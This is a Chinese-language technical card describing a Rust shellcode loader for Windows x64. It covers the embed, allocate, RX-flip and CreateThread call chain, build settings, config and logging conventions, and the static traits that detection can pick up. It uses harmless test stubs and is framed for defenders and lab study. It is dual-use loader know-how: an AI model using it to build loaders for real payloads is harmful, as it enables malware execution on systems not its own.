# Rust 版 Shellcode 加载器（R-C2X-188）
语言/运行时：Rust stable 1.75+（建议基线 1.79+，`std` 静态链接，edition 2021；`windows` crate） ｜ 平台与架构：Windows 10/11 x64（目标三元组 `x86_64-pc-windows-msvc`，工具链 `stable-x86_64-pc-windows-msvc`） ｜ 依赖与版本：`windows` crate 0.58（MIT，启用 `Win32_Foundation`、`Win32_Security`、`Win32_System_Memory`、`Win32_System_Threading`、`Win32_System_Diagnostics_Debug`）、Rust stable 1.75+（D02 第 8 节基线 1.79+）、MSVC 19.3x `link.exe`（VS 2022 Build Tools）与 Windows SDK 10.0.22621、`cargo`/`rustup` ｜ 前提与权限：仅已授权隔离靶场或自建测试虚拟机内运行；自备 shellcode（推荐无害测试桩 `31 C0 C3` 或驻留观测桩 `EB FE`）；当前用户普通权限即可，不跨进程、不需管理员；编译期须存在 `<SHELLCODE_BIN>` 文件，`link.exe` 在 `PATH` 中 ｜ 动作：`include_bytes!` 编译期嵌入只读 `.rdata` → `VirtualAlloc(None, sc.len(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)` → `std::ptr::copy_nonoverlapping` → `VirtualProtect(..., PAGE_EXECUTE_READ, &mut old)` → `FlushInstructionCache` → 函数指针 `transmute` → `CreateThread(None, 0, Some(...), None, 0, None)` → `WaitForSingleObject(h, INFINITE)`（默认）→ `CloseHandle` → `VirtualFree`；`--selftest` 只做只读核对 ｜ 占位符：`<SHELLCODE_BIN>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应交接需求 R-C2X-188，给出一个完整可构建的单文件 Rust 加载器（拼合后保存为 Cargo 项目的 `src/main.rs`，配套清单为 `Cargo.toml`），供防守方与学习者理解「Rust `windows` crate 本进程 shellcode 执行链 + 编译期嵌入载荷 + Rust 工具链静态残留」的机制组成、复现条件与检测观测。程序按清单顺序在当前进程内完成：嵌入只读字节的引用 `sc` → `VirtualAlloc` 分配私有 RW 页 → `std::ptr::copy_nonoverlapping` 复制 → `VirtualProtect` 翻转为 RX（`PAGE_EXECUTE_READ`，非 RWX）→ 指令缓存刷新 → 把页基址重解释为 `extern "system" fn() -> u32` → `CreateThread` 在本进程新建线程执行 → `WaitForSingleObject` 等待（默认 `INFINITE`）→ `CloseHandle` 关闭线程句柄 → `VirtualFree` 释放私有页。

安全边界与适用条件：

- 只作用于**加载器自己的当前进程**（`CreateThread` 而非 `CreateRemoteThread`），不打开其他进程句柄、不写远程内存、不修改 `ntdll`/EDR 钩子、不关闭 ETW/AMSI、不写注册表/服务/计划任务、不监听端口、不联网。实际行为完全由嵌入的自备载荷决定，因此只应使用**自备无害测试桩**。
- 教学推荐两种本机自包含、无网络无持久化的 x64 测试桩：① `31 C0 C3`（`xor eax, eax; ret`，3 字节）：线程立即返回，退出码 0，适合核对完整调用链、JSONL 日志与线程退出码读取；② `EB FE`（`jmp short -2`，2 字节自旋跳转）：线程一直在私有 RX 页内循环、不退出，加载器主线程持续阻塞在 `WaitForSingleObject(h, INFINITE)`，为 `VirtualQuery` 页属性采样与内存扫描提供**稳定观测窗口**。② 的回滚方式是结束这个自建加载器进程（`Stop-Process -Id <本卡加载器PID>`），由内核回收整个进程地址空间与线程。两种桩文件与编译出的 `.exe` 都不提交入库。
- **嵌入不等于加密或隐藏**：`include_bytes!` 把文件字节原样编进 PE 的 `.rdata` 只读节，磁盘上的 EXE 在运行前就已经携带明文载荷；编译完成后修改或删除磁盘上的 `<SHELLCODE_BIN>` 文件不会替换已嵌入字节（`cargo` 会检测 `include_bytes!` 依赖变化并在下次构建时重编）。
- `<SHELLCODE_BIN>` 是清单行声明的**构建期嵌入路径**占位符（D02 第 2.4 节另有运行期读文件用的 `<SHELLCODE_FILE>`，本卡不用后者，避免把「编译期嵌入」和「运行期读盘」混为一谈）。D02 运行期四层配置值中的 `shellcode_bin` 在本卡里只用于**与编译期真实嵌入路径做一致性断言**，防止操作者误以为改环境变量或 JSON 就能在不重新编译的情况下换载荷。
- 配置四层注入、JSON Lines 日志字段与退出码 0–4 按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02，下称 D02）；卡头、分段排布与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。机制对照同族 [Go Shellcode 加载器](../../../../检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md)（R-C2X-42）与库内 [内存保护](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)。
- 证据状态：**文档核对**。本卡按 `windows` crate 0.58 API 签名、Win32 官方文档与 Rust 编译产物结构做静态撰写与文档核对；编写环境**未执行 `cargo build`、未运行加载器、未采集 Sysmon/ETW 实机事件**，故不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`include_bytes!` 只接受字面量表达式且相对路径基准是源文件目录**。Rust 的 `include_bytes!` 宏参数必须是展开后为字符串字面量的表达式，不能直接传运行期 `&str` 变量（传变量会编译报错 `expected a literal`）。本卡写 `include_bytes!(concat!(env!("CARGO_MANIFEST_DIR"), "/payload/shellcode.bin"))`：`env!("CARGO_MANIFEST_DIR")` 取 `Cargo.toml` 所在目录，`concat!` 拼成字面量，保证 `<SHELLCODE_BIN>` 默认相对路径 `payload/shellcode.bin` 相对项目根解析。若直接写 `include_bytes!("payload/shellcode.bin")` 放在 `src/main.rs` 里，编译器会去找 `src/payload/shellcode.bin`（相对当前 `.rs` 文件目录），文件不存在即报 `couldn't read ...`。返回值是 `&'static [u8; N]`，赋给 `&[u8]` 切片后 `.as_ptr()` 与 `.len()` 分别给出嵌入首地址与精确字节数。要换 `<SHELLCODE_BIN>` 路径时，把该 `concat!` 中的字面量改掉再 `cargo build --release`（或使用构建期环境变量 `env!("CSKF_SHELLCODE_BIN_DEFAULT")` 并把宏值设为该字面量路径）。Cargo 的 `[package] name` 只允许 ASCII 字母数字、`-`、`_`，故写 `rust_sc_loader` 而不是中文卡名，产物名为 `target\release\rust_sc_loader.exe`。

2. **`VirtualAlloc` 标志、页粒度与错误读取方式**。清单调用为 `VirtualAlloc(None, sc.len(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)`：`None` 表示由系统选基址；`MEM_COMMIT | MEM_RESERVE`（`0x3000`）同时预留并提交地址空间，保证返回地址立即可写；`PAGE_READWRITE`（`0x04`）分配阶段不设可执行权限，体现「先 RW 写入、后改 RX」的最小权限形态。`windows` 0.58 中首参类型是 `Option<*const c_void>`、大小参数是 `usize`，标志类型为 newtype `VIRTUAL_ALLOCATION_TYPE` 与 `PAGE_PROTECTION_FLAGS`；位或 `|` 可用，但标志位 `0` 不能当 `THREAD_CREATION_FLAGS` 整数字面量直接传，须写 `THREAD_CREATION_FLAGS(0)`（Rust newtype 不做隐式数值转换，这是 windows crate 常见编译错误）。分配以页为粒度向上取整（通常 4096 字节），但 `VirtualProtect` 与 `copy_nonoverlapping` 仍只用精确字节数 `sc.len()`。`VirtualAlloc` 失败返回空指针 `null_mut()` 而不抛异常，须**立刻**用 `std::io::Error::last_os_error()` 读取 Win32 last-error（写日志等操作可能覆盖 last-error）；`VirtualProtect`/`CreateThread`/`CloseHandle`/`VirtualFree` 在 `windows` 0.58 返回 `Result<(), windows::core::Error>` / `Result<HANDLE, ...>`，其 `HRESULT` 低 16 位（`code.0 & 0xFFFF`）即原始 Win32 错误码。

3. **`copy_nonoverlapping` 的 unsafe 契约与 `VirtualProtect` 翻转**。`std::ptr::copy_nonoverlapping(sc.as_ptr(), buf as *const u8 as *mut u8, sc.len())` 是原生指针 memcpy：调用者必须保证源缓冲有效可读 `sc.len()` 字节、目的缓冲有效可写同样长度、两段区间**不重叠**且指针非空对齐（`u8` 对齐为 1）。本卡源是只读静态 `.rdata` 嵌入切片、目的是刚由 `VirtualAlloc` 返回的全新私有页，天然不重叠，因此不使用带重叠检查语义的 `copy`。复制后调用 `VirtualProtect(buf, sc.len(), PAGE_EXECUTE_READ, &mut old)` 把页改成 RX（`0x20`）：第 4 参 `&mut old` 必须是可写变量，不能传空指针，返回的旧保护值保存在 `old`（本卡只用于日志核对不打印原始地址）。随后补充 `FlushInstructionCache(GetCurrentProcess(), buf, sc.len())`：x64 数据/指令缓存一致性通常由硬件保证，部分平台上该调用是近似空操作，但写入代码后刷新指令缓存是 Win32 官方契约；其首参 `GetCurrentProcess()` 返回的是**伪句柄**（常量 `-1`），**绝不能对它调用 `CloseHandle`**，否则可能误关真实句柄或报无效句柄错误（本卡只把它传给 `FlushInstructionCache`，不关闭）。自修改/自解码型载荷若在 RX 页内回写自身会触发访问违例，需要 RWX 才会运行，但 RWX 持久存在会显著增加检测面，本卡按清单固定走 RW→RX。

4. **`transmute` 函数指针与 `CreateThread` 的 `LPTHREAD_START_ROUTINE` 类型差异**。清单写 `let f: extern "system" fn() -> u32 = std::mem::transmute(buf);`。在 Windows x64 上 `extern "system"` 即 Microsoft x64 调用约定，函数指针与数据指针同为 8 字节，`transmute` 在尺寸相等时合法；这是 unsafe 操作，编译器无法替你验证目标地址确实是可执行代码入口，安全性完全建立在前面 `VirtualProtect(PAGE_EXECUTE_READ)` 成功的前提上。易错点在于 `windows` crate 0.58 的 `LPTHREAD_START_ROUTINE` 实际定义为 `Option<unsafe extern "system" fn(*mut core::ffi::c_void) -> u32>`（带 1 个参数且为 `unsafe fn`），若把类型为 `extern "system" fn() -> u32` 的 `f` 直接写成 `Some(f)` 会报 `mismatched types`。本卡先保留清单原句得到 `f`，再用一次函数指针间 `transmute` 把 `f` 重解释为 `unsafe extern "system" fn(*mut c_void) -> u32` 后包成 `Some(...)`：x64 ABI 下调用方仍把 `lpParameter`（本卡为 `None`，即 `NULL`）放入 `RCX` 寄存器，0 形参函数体不读取 `RCX` 也不依赖栈上额外实参槽，函数执行 `ret` 时把 `EAX` 的 `u32` 作为线程退出码交回系统。

5. **为什么裸 shellcode 用 `ret` 就能干净结束线程**。`CreateThread` 创建的线程并不是直接「跳进去就永远无人接管」：Windows 用户态线程由系统 `RtlUserThreadStart` / `BaseThreadInitThunk` 启动包装器调用 `lpStartAddress(lpParameter)`，调用前已在栈上放好返回地址。因此像 `31 C0 C3` 这样以 `ret` 结尾的位置无关代码执行 `ret` 后会回到系统线程包装器，包装器以 `EAX`（此处 0）调用 `ExitThread`，线程正常终止。但如果自备载荷用 `ExitProcess` 结束进程，会直接杀死整个加载器宿主进程，后面的 `WaitForSingleObject` 返回与日志写不出来；若载荷死循环（如 `EB FE`）或永不返回，则线程长期驻留。`CreateThread` 参数 `None, 0, Some(...), None, 0, None` 依次为：默认安全属性（句柄不继承）、默认栈大小、入口函数、无线程参数（`None`）、`THREAD_CREATION_FLAGS(0)`（立即运行而非 `CREATE_SUSPENDED` 挂起创建）、不取回线程 ID（`None`）。创建的是本进程内线程，不产生 `CreateRemoteThread`。

6. **`WaitForSingleObject` 结果分支与 use-after-free 防护**。默认 `--wait-ms 0` 映射为 `INFINITE`（`0xFFFFFFFF`），调用即清单的 `WaitForSingleObject(h, INFINITE)`，主线程一直阻塞到载荷线程退出。返回 `WAIT_OBJECT_0`（`0`）表示线程对象已 signaled（线程结束），此时先用 `GetExitCodeThread(h, &mut code)` 读取退出码（仅记入日志，非 0 也不把加载器判为失败），再 `CloseHandle(h)` 关闭**线程句柄**，最后 `VirtualFree(buf, 0, MEM_RELEASE)` 释放私有内存（`MEM_RELEASE` 释放整个预留区，`dwSize` 必须为 0，释放前**不需要**把 RX 改回 RW）。反过来，`WAIT_TIMEOUT` 或 `WAIT_FAILED` 时载荷线程**可能仍在执行该页代码**：`CloseHandle` 只减少句柄引用计数，**不会终止线程**；此时绝不能 `VirtualFree` 或清零代码页（否则正在取指执行的线程会立刻触发访问违例崩溃）。本卡在这两个分支关闭句柄后调用 `region.detach()` 放弃主动释放内存、记日志并返回非 0 退出码让进程结束，由 Windows 内核在进程销毁时统一终止剩余线程并回收私有页。这是本卡刻意保留的教学对照点：用超时参数观测「未终止载荷不能直接释放执行页」的失败分支。

7. **工具链与 `Cargo.toml` release 配置**。`[profile.release]` 按清单写 `opt-level = 3`（优化级别 3）、`lto = true`（跨 crate 链接时优化，会把 `windows` crate 内大量包装函数内联/裁剪）、`strip = true`（`-C strip=symbols`，剥离符号表与调试信息）。工具链为 `stable-x86_64-pc-windows-msvc`（默认 host 工具链配成它时直接 `cargo build --release`，或显式 `cargo build --release --target x86_64-pc-windows-msvc`），链接器走 MSVC `link.exe`，因此必须在「x64 Native Tools Command Prompt for VS 2022」或已执行 `vcvars64.bat` 的环境中构建（只装 Rust 而不装 VS Build Tools / Windows SDK 时，链接阶段会报找不到 `link.exe` 或系统库）。Rust 1.75+ 满足清单下限，`windows` 0.58 要求的最低 Rust 版本低于该线；D02 第 8 节基线为 Rust 1.79+，教学环境建议直接用当前受支持的 stable。默认未加 `panic = "abort"`，保留 `unwind` panic 运行时（若另做对比实验改成 `panic = "abort"`，panic 展开代码减少、体积变小，但 panic 消息字符串与 `core::panicking` 引用仍会存在，且跨 FFI 边界 panic 行为改变，不在本卡默认构建内）。

8. **静态特征逐项解释与常见误判**（详细观测见收尾「对应检测观测」）：
   - **体积偏大**：`windows` crate 本身只是 FFI 声明薄封装，真正占体积的是静态链接进来的 Rust `std`（线程局部存储、堆分配封装、字符串格式化、错误处理与默认 `unwind` 的 panic 运行时）。开启 `opt-level=3, lto=true, strip=true` 后通常仍是数百 KiB 量级的 PE（随 rustc 版本与依赖裁剪浮动，具体数值写卡时未实测），明显大于同等几行 Win32 汇编/C stub，但通常小于静态自带 GC 与调度器的 Go 可执行文件（见 [GoShellcode加载器.md](../../../../检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md) 对照表）。
   - **`rustc` 版本串与 `/rustc/` 源路径残留**：Rust `std` 编译进二进制的 panic `Location` 结构体引用源码路径，典型形如 `/rustc/<40位十六进制commit>/library/core/src/...`（或 `/rustc/<hash>/library/std/src/...`），同时 LLVM/rustc 后端与标准库内嵌字符串中可见 `rustc` 相关版本或编译器标识字符串。这些字符串位于只读数据节，`strip = true` **不会**删除它们（strip 去的是符号表/调试节，不是 `.rdata` 里的 `&str` 内容）。
   - **`core::panicking` 与 panic 格式化字符串**：切片索引越界（`index out of bounds: the len is ...`）、`Option::unwrap`/`Result::unwrap`（`called Option::unwrap() on a None value` 等）、`panicked at`、`thread '` 与 `core::panicking` 模块路径/相关函数命名串来自 Rust 标准库 panic 路径。即使业务代码刻意不写 `.unwrap()`，只要 `std` 内部路径未被 LTO 完全消除，仍常有部分 panic 串残留；反过来若所有 panic 路径都被裁剪干净，这些字符串变少也**不能反证**程序不是 Rust 写的。
   - **`.rdata` 中 `src\main.rs`**：panic location 的文件名串来自编译期 `Location::caller()`，以当前 crate 相对路径记录；Windows MSVC 下构建时路径分隔符为反斜杠，故 `.rdata` 常见 ASCII 串 `src\main.rs`（若构建目录或 `remap-path-prefix` 配置不同，也可能带更长前缀或正斜杠）。它与嵌入载荷一起位于 `.rdata`，所以该节既含普通字符串又含高熵载荷字节。合法 Rust 程序（ripgrep、fd、各类 Rust 编译的运维工具）同样普遍含 `src\main.rs`、`core::panicking` 与 `/rustc/`，**这些字符串只能证明「Rust 编译器产物」，单独命中绝不能定性恶意**。
   - **`.rustc` 节（新版 rustc 存在时）**：部分新版 rustc 在 MSVC PE 目标上会产出名为 `.rustc` 的节（用于携带 Rust 编译器元数据相关数据；其出现与具体 rustc 版本、crate 类型和构建选项有关，本卡写卡时未逐版本实测，确切起始版本标为待核实）。有 `.rustc` 节是强 Rust 指示；没有 `.rustc` 节也不代表不是 Rust（例如较旧工具链或未生成该节的构建）。可用 `dumpbin /headers` 或 PE 解析器核对节表。
   - **导入表精简的准确含义**：清单指出导入表含 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 等少数项——从**业务加载 API** 角度看确实如此，这几个敏感内存/线程 API 直接出现在静态导入表（IAT）里（通常挂在 `kernel32.dll` 或对应 `api-ms-win-core-*` 导入库下），不像 C 哈希解析加载器那样从 IAT 消失，也不像 Go 那样只以 `.rdata` 明文字符串延迟 `GetProcAddress` 解析。但要纠偏一个常见误判：Rust `std` 静态运行时会带入一批基础 `kernel32.dll`/`ntdll.dll`（及 UCRT，视 CRT 链接方式）导入，例如 `GetLastError`、`GetProcessHeap`/`HeapAlloc`、`GetStdHandle`/`WriteFile`、`ExitProcess`、`QueryPerformanceCounter`、`RtlCaptureContext` 等，所以 IAT **不是只有 3–5 个函数**。正确判读口径是「DLL 种类少、业务加载 API 直接可查到、但伴随一批 Rust `std` 基础导入」，把 IAT 函数列表与 C stub、Go 和 Rust 三种工具链基线对照，而非死抠「IAT 总数少于 N 个」。

9. **错误码、日志脱敏与 Rust panic 边界**。程序内可预期错误统一用 `CardError` 携带 D02 退出码（0–4）与短码（`E_ARG`/`E_JSON`/`E_VERIFY`/`E_PERM`/`E_INTERNAL`/`E_TIMEOUT`/`E_OK`），由 `main` 向 `stderr` 写一条 JSON Lines `fatal` 后 `std::process::exit(code)`。日志脱敏按 D02 第 4.3 节：不打印载荷原文或内存绝对地址，`bytes` 只记嵌入/复制字节数，辅助核对只记前 16 字节十六进制（不足 16 字节按实际长度）与总长度——这是 D02 明确允许的替代摘要形式（3 字节测试桩的前 16 字节 hex 等于其全部字节，仅作本地核对，真实自备载荷不应在公开归档日志中暴露特征前缀，故教学示例只用公开无害测试桩的 hex）。日志通过 `stderr.lock()` + `writeln!` 并忽略写入结果，管道关闭时不会像 Rust `eprintln!` 那样因写失败 panic。若程序自身因未预见 bug 触发 Rust panic（正常路径不主动 panic），Rust 默认 panic 处理器会向 `stderr` 打印**非 JSONL 的多行文本**（含 `src\main.rs` 行号路径）并以退出码 `101` 结束，不在 D02 0–4 表内，在「预期行为与失败分支」中单列。Ctrl+C 或外部 `Stop-Process` 强制结束进程时，退出码由 Windows 退出状态决定（如 `0xC000013A`），同样不走 D02 退出码表。

10. **`--selftest` 与单元测试的只读保证**。`--selftest` 只做四层配置合并与校验、`include_bytes!` 嵌入字节长度/前 16 字节 hex 核对、x86_64 目标架构编译期核对，向 `stdout` 打印一行摘要 JSON 并退出 0；它**不调用** `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree`，不分配任何可执行页、不创建线程，唯一系统交互是读可选 JSON 配置文件与写 `stderr`/`stdout`。`cargo test` 运行的 `#[cfg(test)]` 单元测试只测纯内存函数（JSON 解析、转义、路径归一化、四层优先级选择、参数解析与 FNV-1a 校验值），不触碰环境变量全局状态、不调用 Win32 API、不执行 shellcode。注意两者所在的 crate 都含 `include_bytes!` 嵌入声明，因此即使跑 `--selftest` 或 `cargo test`，编译前也必须存在默认路径的 `<SHELLCODE_BIN>` 文件。

## 配置、占位符与日志

D02 已有占位符中，本卡只用 `<CONFIG_FILE>` 与 `<LOG_LEVEL>` 两个运行期占位符；`<SHELLCODE_BIN>` 为 R-C2X-188 清单行专有占位符，按 D02 命名风格在本卡声明四层映射（跨卡复用前由维护者登记 D02 第 2 节与 D18 术语表）。命令行专有选项（不新增尖括号占位符）：`--selftest`、`--wait-ms <0..600000>`（0 表示按清单使用 `INFINITE`，非 0 为等待毫秒上限，默认 0）、`--help`。合并优先级为命令行 > `CSKF_*` 环境变量（空串视为未设置）> JSON 字段 > 编译期默认宏对应常量。

| 占位符 | 类型与默认值（D02 / 清单） | JSON 字段 | 环境变量 | 编译期宏 / 代码常量 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定或 `CSKF_CONFIG` 指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT`（代码常量 `DEFAULT_CONFIG_PATH`） | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与 `NaN`/`Infinity`、嵌套 ≤64 层 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT`（代码常量 `DEFAULT_LOG_LEVEL`） | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写；非法枚举退出 1（`E_ARG`），JSON 非字符串退出 3（`E_VERIFY`） |
| `<SHELLCODE_BIN>`（清单 R-C2X-188 专有） | path，默认 `./payload/shellcode.bin`（归一化后 `payload/shellcode.bin`）；长度 ≤260 字符，不含 `..` 段 | `shellcode_bin` | `CSKF_SHELLCODE_BIN` | `CSKF_SHELLCODE_BIN_DEFAULT`（代码常量 `EMBEDDED_REL_PATH`，对应 `include_bytes!` 字面量路径） | `--shellcode-bin` | **编译期**由 `include_bytes!` 嵌入 `.rdata` 的文件路径；运行期四层值必须与编译期嵌入路径归一化一致，不一致退出 3（`E_VERIFY`）提示改源码重编译，绝不静默改为运行期读盘 |

Cargo 项目目录结构（在隔离靶场临时目录内自建，非仓库目录）：

```text
cskf-rust-loader/
  Cargo.toml                  # 包清单与 release 配置（见下方 TOML）
  src/main.rs                 # 本卡「## 代码单元」第 1–13 段按序拼合
  payload/shellcode.bin       # <SHELLCODE_BIN> 默认位置，自备测试桩，不入库
```

配套项目清单 `Cargo.toml`（完整可构建配置，不属于 `src/main.rs` 分段拼合；`windows` 版本锁定 `0.58` 兼容线，`Cargo.lock` 由本地首次 `cargo build` 生成且不提交到本仓库）：

```toml
[package]
name = "rust_sc_loader"
version = "0.1.0"
edition = "2021"

[dependencies]
windows = { version = "0.58", features = [
  "Win32_Foundation",
  "Win32_Security",
  "Win32_System_Memory",
  "Win32_System_Threading",
  "Win32_System_Diagnostics_Debug",
] }

[profile.release]
opt-level = 3
lto = true
strip = true
```

条件：仅在隔离靶场临时项目目录使用；首次构建需能从本机缓存或离线 vendor 目录取得 `windows = 0.58` 及其依赖（纯离线环境提前用 `cargo vendor` 备好），链接需 MSVC `link.exe` 与 Windows SDK；`Win32_Security` 特性不可省，因为 `CreateThread` 形参引用 `SECURITY_ATTRIBUTES`。
检测/噪声：`Cargo.toml` 本身只在构建期被 `cargo` 读取；构建动作会产生 `cargo`/`rustc`/`link.exe` 子进程（Sysmon 1/4688 与大量编译中间文件写入），属于开发构建遥测而非加载器运行行为，与靶场运行观测分开采集。

隔离靶场 `cskf.json` 示例（仅本卡用到的字段，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "log_level": "INFO",
  "shellcode_bin": "./payload/shellcode.bin"
}
```

条件：默认路径 `./cskf.json` 不存在时跳过 JSON 层并记一次 `config.default_missing` WARN；显式 `--config` 或 `CSKF_CONFIG` 指定但文件不存在退出 1（`E_ARG`），目录路径当显式配置同样退出 1；JSON 语法错误、BOM、非 UTF-8、重复键、空文件、顶层非对象、超 1 MiB 或尾随内容退出 3（`E_JSON`）；`log_level`/`shellcode_bin` JSON 值不是字符串退出 3（`E_VERIFY`）。`shellcode_bin` 写 `./payload/shellcode.bin` 或 `payload/shellcode.bin` 均可（归一化后一致），改成其他路径则退出 3 提醒重新编译嵌入。
检测/噪声：读取配置只产生普通文件读访问（EDR/审计文件事件，Sysmon 默认不记录文件读取），不产生内存分配可执行页或线程创建；`config.loaded` 只记级别、等待毫秒、是否加载 JSON 与归一化相对标签，不打印配置原文、内存地址或载荷内容，未知字段只记个数不记键名与值。

`stderr` 日志按 D02 第 4 节输出 JSON Lines（UTF-8 无 BOM，行尾 `\n`，每行一个 JSON 对象），**不新增扩展字段**：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`（`DEBUG`/`INFO`/`WARN`/`ERROR`）、`component`（固定 `rust-sc-loader`）、`event`、`session_id`（恒 `""`）、`task_id`（恒 `""`）、`rc`（0–4，与进程退出码分类一致；非致命 WARN 记 0）、`msg`（单行 ≤256 字符，已 JSON 转义），可选 `err`、`bytes`、`duration_ms`。事件名清单：`config.default_missing`（WARN）、`config.unknown_fields`（WARN）、`config.loaded`、`selftest.begin`、`selftest.ok`、`mem.alloc.rw`、`mem.copy`（DEBUG）、`mem.protect.rx`、`mem.icache.warn`（WARN）、`thread.create`、`thread.exited`、`handle.closed`、`handle.close_failed`（WARN）、`mem.freed`、`thread.timeout`（WARN）、`fatal`（ERROR）。

虚构的成功流程日志示例（以 `31 C0 C3` 测试桩、`log_level=DEBUG` 为例；时间戳为示意值，不是实测输出，不含绝对内存地址）：

```jsonl
{"ts":"2026-12-23T08:00:00.101Z","level":"INFO","component":"rust-sc-loader","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=DEBUG wait_ms=INFINITE json_loaded=true sc_label=payload/shellcode.bin"}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"rust-sc-loader","event":"mem.alloc.rw","session_id":"","task_id":"","rc":0,"msg":"VirtualAlloc MEM_COMMIT|MEM_RESERVE PAGE_READWRITE ok","bytes":3}
{"ts":"2026-12-23T08:00:00.121Z","level":"DEBUG","component":"rust-sc-loader","event":"mem.copy","session_id":"","task_id":"","rc":0,"msg":"copy_nonoverlapping completed into RW region","bytes":3}
{"ts":"2026-12-23T08:00:00.122Z","level":"INFO","component":"rust-sc-loader","event":"mem.protect.rx","session_id":"","task_id":"","rc":0,"msg":"VirtualProtect PAGE_EXECUTE_READ ok","bytes":3,"duration_ms":0}
{"ts":"2026-12-23T08:00:00.124Z","level":"INFO","component":"rust-sc-loader","event":"thread.create","session_id":"","task_id":"","rc":0,"msg":"CreateThread ok: local process thread started at RX entry"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"rust-sc-loader","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"WaitForSingleObject WAIT_OBJECT_0; thread exit_code=0","duration_ms":1}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"rust-sc-loader","event":"handle.closed","session_id":"","task_id":"","rc":0,"msg":"CloseHandle on thread handle ok"}
{"ts":"2026-12-23T08:00:00.127Z","level":"INFO","component":"rust-sc-loader","event":"mem.freed","session_id":"","task_id":"","rc":0,"msg":"VirtualFree MEM_RELEASE ok after thread exit","bytes":3}
```

条件：仅在已授权隔离靶场运行加载器时产生；查看时把 `stderr` 重定向到仅当前用户可读写的受控临时文件，用完删除，不提交入库；每行可用 `jq -c .` 校验。`--log-level DEBUG` 才会写出 `mem.copy`；默认 `INFO` 下不输出该 DEBUG 行。
检测/噪声：以上日志是本程序自产记录，不是 Windows 系统遥测，也不等于 EDR/Sysmon 事件；`msg` 不含绝对地址、载荷全文、密钥或令牌，测试桩 `31 C0 C3` 的退出码 0 与 `thread.exited` 对应，外部结束自旋桩进程时看不到 `thread.exited`/`mem.freed` 而是进程终止。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help` 打印用法（不读配置、不碰内存）；`--selftest` 只读自检通过；正式链路载荷线程退出（`WAIT_OBJECT_0`）、`CloseHandle` 与 `VirtualFree` 完成（载荷自身退出码非 0 不改变加载器退出码，只记入 `thread.exited` 的 `msg`） |
| 1 | `E_ARG` | 未知命令行参数、选项缺值或空值；`--wait-ms` 非十进制或 >600000；`--log-level` 非四值枚举；`shellcode_bin` 为空、含 `..` 段、含 NUL 或超 260 字符；显式 `--config`/`CSKF_CONFIG` 路径不存在或指向目录；嵌入字节为空或超 16 MiB；Win32 返回 `ERROR_INVALID_PARAMETER`(87) |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `WaitForSingleObject` 返回 `WAIT_FAILED` 且 last-error 非权限/参数类；`--wait-ms` 非 0 时返回 `WAIT_TIMEOUT`（超时分支关闭句柄、保留页不释放，进程退出由 OS 回收）；`VirtualAlloc`/`VirtualProtect`/`CreateThread`/`VirtualFree` 的非权限非参数系统失败（如内存不足 8、提交限额 1455）；配置文件非常见 I/O 失败 |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、空文件、顶层非对象、超 1 MiB、嵌套超 64 层或尾随内容（`E_JSON`）；`log_level`/`shellcode_bin` JSON 字段类型非字符串、非 x86_64 构建、`shellcode_bin` 运行期值与编译期嵌入路径不一致（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件读取权限被拒（`std::io::ErrorKind::PermissionDenied`）；`VirtualAlloc`/`VirtualProtect`/`CreateThread`/`VirtualFree`/`WaitForSingleObject` 返回 Win32 `ERROR_ACCESS_DENIED`(5) 或 `ERROR_INVALID_HANDLE`(6) |

构建：在 `Cargo.toml` 所在目录执行 `cargo build --release --target x86_64-pc-windows-msvc`（Rust stable 1.75+，建议基线 1.79+；`windows` crate 0.58；默认 host 已设为 `stable-x86_64-pc-windows-msvc` 时直接 `cargo build --release` 等价；须在已加载 MSVC 19.3x `link.exe` 与 Windows SDK 10.0.22621 环境的路径下运行，如 VS 2022 x64 Native Tools 命令行；`[profile.release]` 为 `opt-level = 3, lto = true, strip = true`；编译前须自备 `<SHELLCODE_BIN>` 文件，靶场生成无害测试桩示例：PowerShell `New-Item -ItemType Directory -Force payload; [IO.File]::WriteAllBytes('payload\shellcode.bin',[byte[]](0x31,0xC0,0xC3))`；产物 `target\release\rust_sc_loader.exe` 与 `target/`、`.bin` 均不提交）。

